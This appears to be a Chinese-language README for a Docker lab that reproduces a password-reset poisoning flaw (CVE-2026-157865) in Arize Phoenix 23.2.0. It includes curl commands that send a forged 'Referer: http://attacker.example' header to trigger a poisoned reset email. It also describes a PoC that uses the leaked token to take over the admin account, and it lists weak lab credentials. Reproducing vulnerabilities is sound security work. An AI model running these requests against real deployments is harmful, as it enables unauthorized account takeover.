# Arize Phoenix 23.2.0 —— 复现镜像 + CVE-2026-157865 复现交付

本目录是交付根目录：一个 Arize Phoenix **23.2.0** 通用复现镜像（`role=repro`，单容器内并排跑两个
23.2.0 实例 + 一个 lab 邮件收件池），以及 CVE-2026-157865
（CWE-640 弱密码找回：未认证的 `POST /auth/password-reset-email` 把客户端可控的 `Referer` 头当成重置
链接的基址，伪造 `Referer` 后 Phoenix 真的寄出一封「域名是攻击者、token 有效」的重置邮件；受害者点击
即把 token 交给攻击者，攻击者用它 `POST /auth/password-reset` 设置新口令接管账号，含管理员）的
PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-157865.md`
- PoC：`poc/cve-2026-157865.py`；证据：`evidence/CVE-2026-157865.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-157865-nvd-candidates.md`

## 镜像

- 交付镜像 tag：`phoenix:23.2.0`；digest：`sha256:748030e9fd673cda4a5ec4b758a5227502864dc3efadf28c9984cf14cbc98b0c`
- 交付 tar：项目根 `*.tar`（`tar_bytes=972653056`，`tar_sha256=5cff3c9fda811429c84c79a08fbc71ec4ae7514552eb344caaf82bdcd5e1a411`；
  以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）
- 构建：`docker.1ms.run/library/python:3.12-slim` + `pip install arize-phoenix==23.2.0`（PyPI 最新发布版，
  `pip check` 通过）。上游**暂无修复版本**；公告推荐的是设 `PHOENIX_CSRF_TRUSTED_ORIGINS` 的绕过缓解，
  镜像里用第二个实例演示该缓解（同一份 23.2.0 代码，只是环境变量不同）。
- 构建文件（Dockerfile / entrypoint / 邮件收件池脚本）已归档到兄弟目录 `phoenix_23.2.0_build/`
  （不在交付目录内）。
- 镜像本身不含私有前缀；tar 与镜像名按原样导入即可。

## 导入镜像

```bash
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^phoenix:23\.2\.0$' | head -1)
echo "$IMG"                                    # phoenix:23.2.0
sha256sum *.tar                                # 与 MANIFEST.json 的 tar_sha256 / tar_bytes 对照
docker image inspect phoenix:23.2.0 --format '{{.Id}}'   # 与 MANIFEST.json 的 image.digest 对照
```

## 启动

```bash
docker run -d --name phoenix_157865 \
  -p 127.0.0.1:26006:6006 \
  -p 127.0.0.1:26007:6007 \
  -p 127.0.0.1:26080:6080 \
  phoenix:23.2.0
# 等就绪（约 15–25 秒：两个 Phoenix 实例各自迁移 SQLite schema）
for i in $(seq 1 60); do docker logs phoenix_157865 2>&1 | grep -q 'lab ready' && break; sleep 3; done
docker logs phoenix_157865 | tail -2
docker port phoenix_157865   # 6006 -> 127.0.0.1:26006, 6007 -> 127.0.0.1:26007, 6080 -> 127.0.0.1:26080
```

容器内端口：

| 端口 | 作用 |
|---|---|
| 6006 | **Phoenix 23.2.0 默认配置**（未设 `PHOENIX_CSRF_TRUSTED_ORIGINS`）—— 受影响实例，PoC 的 `--target` |
| 6007 | **Phoenix 23.2.0 + `PHOENIX_CSRF_TRUSTED_ORIGINS=http://phoenix.trusted.example`** —— 公告推荐的绕过缓解（对照；PoC 自动用 target 端口 +1） |
| 6080 | lab 邮件收件池 HTTP API（`GET /messages`、`POST /messages/clear`、`GET /health`）；SMTP 收件在容器内 `127.0.0.1:1025`，不对外发布 |

两个实例各自独立的 SQLite（`/var/lib/phoenix/vuln`、`/var/lib/phoenix/ctl`），同一套环境变量（由
`/usr/local/bin/entrypoint.sh` 导出）：

```
PHOENIX_ENABLE_AUTH=true
PHOENIX_SECRET=phoenix-lab-secret-157865-0123456789abcdef0123
PHOENIX_ADMINS=phoenix-admin=admin@phoenix.lab        # 启动时创建的管理员（随机口令、reset_password=true）
PHOENIX_DEFAULT_ADMIN_INITIAL_PASSWORD=LabAdminPassw0rd232
PHOENIX_SMTP_HOSTNAME=127.0.0.1  PHOENIX_SMTP_PORT=1025
PHOENIX_SMTP_USERNAME=phoenixlab PHOENIX_SMTP_PASSWORD=phoenixlab-smtp-pass-157865
PHOENIX_SMTP_MAIL_FROM=noreply@phoenix.lab  PHOENIX_SMTP_VALIDATE_CERTS=false
PHOENIX_TELEMETRY_ENABLED=false  PHOENIX_ALLOW_EXTERNAL_RESOURCES=false
PHOENIX_DISABLE_MODEL_COST_AUTO_UPDATE=true
# 实例 A（6006）不设 PHOENIX_CSRF_TRUSTED_ORIGINS；实例 B（6007）设 http://phoenix.trusted.example
```

启动时 seed（两个实例相同）：

- 管理员 `admin@phoenix.lab`（`PHOENIX_ADMINS=phoenix-admin=admin@phoenix.lab`；随机口令、
  `reset_password=true`），即本 CVE 的受害者账号
- Phoenix 内置默认管理员 `admin@localhost` / 口令 `LabAdminPassw0rd232`（`PHOENIX_DEFAULT_ADMIN_INITIAL_PASSWORD`）。
  注意：`admin@localhost` 过不了 `email_validator` 的域名校验（没有点），Phoenix 会跳过给它发重置邮件，
  所以漏洞复现用的是上面的 `admin@phoenix.lab`

**安全提示**：这些口令/密钥是实验用的弱口令，镜像只用于本地复现；不要发布到公网或不可信网络。
默认不要用 `-P`（会发布到宿主所有接口）；本 README 示例都绑定 `127.0.0.1`。`-P` 每次运行端口都不同，
用 `docker port <容器名>` 现查。

## 一键验证

```bash
curl -s --noproxy '*' -o /dev/null -w '6006 anon GET /v1/users -> %{http_code}\n' http://127.0.0.1:26006/v1/users   # 401
curl -s --noproxy '*' http://127.0.0.1:26080/health

# 触发（未认证，伪造 Referer）
curl -s --noproxy '*' -o /dev/null -w 'reset-email(vuln) -> %{http_code}\n' \
  -X POST -H 'Content-Type: application/json' -H 'Referer: http://attacker.example' \
  -d '{"email":"admin@phoenix.lab"}' http://127.0.0.1:26006/auth/password-reset-email      # 204
curl -s --noproxy '*' http://127.0.0.1:26080/messages | python3 -m json.tool | grep -o 'http://attacker.example[^"]*'
# 受影响实例 (26006) 的邮件里重置链接是 http://attacker.example/reset-password-with-token?token=<JWT>（漏洞）

# 对照（workaround 实例，同一伪造 Referer）
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' -H 'Referer: http://attacker.example' \
  -d '{"email":"admin@phoenix.lab"}' http://127.0.0.1:26007/auth/password-reset-email   # 401 untrusted referer，且不发信
```

复现 CVE-2026-157865（PoC 自带基线重置，可重复运行；会改 26006 实例的管理员口令）：

```bash
python3 poc/cve-2026-157865.py --target http://127.0.0.1:26006
# 末行应为：REPRO_VERDICT: PASS ...
```

一体化抓包 + nonce 绑定 + 校验（需要 dumpcap/tshark，见插件 preflight）：

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-157865.py \
  --project "$PWD" --target http://127.0.0.1:26006 --cve CVE-2026-157865 \
  --capture-filter "tcp port 26006 or tcp port 26007 or tcp port 26080" --iface lo \
  --update-manifest --force
# 末行：REPRO_VERIFY: PASS
```

PoC 说明：

- 开头 `time.sleep(1.0)`、结尾 `time.sleep(1.5)` 用来等 `dumpcap` 附着并让 pcapng 缓冲落盘。
- 抓包过滤同时覆盖 26006（受影响实例）、26007（workaround 对照实例）与 26080（邮件收件池 API），
  **同一份 PCAP 里既有触发流量也有对照流量**；所有请求都带 `X-Repro-Nonce: <REPRO_NONCE>`。
- 邮件收件池是「受害者邮箱」的 lab 替身：PoC 从邮件里读出被注入的链接（真实攻击中受害者点击该链接
  即把同一个 token 送给攻击者主机），随后用这个 token `POST /auth/password-reset` 设置口令、`POST
  /auth/login` 登录并用仅管理员可用的 `GET/POST /v1/users` 证明接管。

## 已知现象

- 首次启动约 15–25 秒（两个实例各自建 schema）；日志出现 `[entrypoint] lab ready: ...` 后即可用。
- 容器重启会复用容器内已建好的数据库与已 seed 数据；想回到干净状态请 `docker rm -f` 后重新 `docker run`。
- 默认 IP 限速（0.5 req/s）在连续调用 `/auth/*` 时会返回 HTTP 429；PoC 对 429 做 3 秒重试（本次运行
  触发了 2 次 429，重试后成功）。要压掉限速可另加 `PHOENIX_DISABLE_RATE_LIMIT=true`（本镜像没设，按默认）。
- 26006 被 PoC 打过之后管理员口令变成 `AttackerTakeover157865`；PoC 下次运行开始时会先用合法 Referer
  走一遍重置，把口令设回 `LabAdminPassw0rd232`，并删掉上次创建的 `pwned-by-attacker@phoenix.lab`。
- 26006 实例启动日志里会出现默认 warning（`CSRF protection can be enabled by listing trusted origins
  via the PHOENIX_CSRF_TRUSTED_ORIGINS environment variable...`）——这正是漏洞成立的前提。
- 邮件收件池的 SMTP 需要 STARTTLS（Phoenix 的 `SimpleEmailSender` 先试 STARTTLS、再试 SSL，没有 PLAIN），
  所以 Mailbox 自带自签证书并接受任意 AUTH 凭据。
- 扩展检索（`docs/CVE-2026-157865-nvd-candidates.md`）命中 367 条、候选 366 条、已选 0 条（未扩展）。

## 本环境不展示什么（边界）

- 上游**没有修复版**（PyPI 最新就是 23.2.0，GitHub `main` 仍用 Referer），因此对照是公告给出的绕过缓解
  `PHOENIX_CSRF_TRUSTED_ORIGINS`，不是「修复版」。NVD 引用的 commit `77675c9` 其实是引入漏洞的提交
  （见报告 §7）。
- 「受害者点击链接」这一步没有真实浏览器：邮件收件池是邮件落点，PoC 从邮件里读出链接并用其中的 token
  完成重置。攻击者主机 `http://attacker.example` 是不可解析的占位域名，PoC 断言邮件里的链接确实指向它，
  而不去访问它。
- 邮件发送走容器内 SMTP 收件池（`127.0.0.1:1025`，STARTTLS + 任意 AUTH，不校验证书），不是真实邮件服务器。
- 只验证 `auth_method=LOCAL` 账号路径；OAuth2/LDAP 账号此路不通（代码里直接 204 不发信）。只实测 23.2.0。
- 两个实例在同一容器内并排、共享一个邮件收件池、各自独立 SQLite；真实部署通常只跑一个实例。
- 镜像为 `role=repro`（普通应用镜像），不是固件/整机仿真镜像。

## 交付文件清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像 digest、tar 校验和、CVE 条目、nonce、PCAP 绑定 |
| `REPORT-CVE-2026-157865.md` | 复现报告（结论、前置条件、环境、步骤、PCAP 逐请求摘要、边界） |
| `poc/cve-2026-157865.py` | PoC（自包含，可重复运行，末行 `REPRO_VERDICT`） |
| `evidence/CVE-2026-157865.pcap` | 真实抓包（见 `SHA256SUMS` / `MAP.tsv`） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | PCAP 校验和与抓包溯源 |
| `docs/CVE-2026-157865-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索结果 |
| `*.tar` | 镜像交付 tar（`docker load -i` 导入） |

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-157865 | PASS | 296 | evidence/CVE-2026-157865.pcap | poc/cve-2026-157865.py | REPORT-CVE-2026-157865.md | phoenix 23.2.0 unauthenticated POST /auth/password-reset-email with Referer http://attacker.example e-mailed a valid reset link http://attacker.example/reset-password-with-token?token=<196 chars> to admin@phoenix.lab; POST /auth/password-reset with that token set the admin password; POST /auth/login + GET /v1/users + POST /v1/users succeeded as ADMIN and the old password got 401; with PHOENIX_CSRF_TRUSTED_ORIGINS the same forged Referer got HTTP 401 and no mail |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
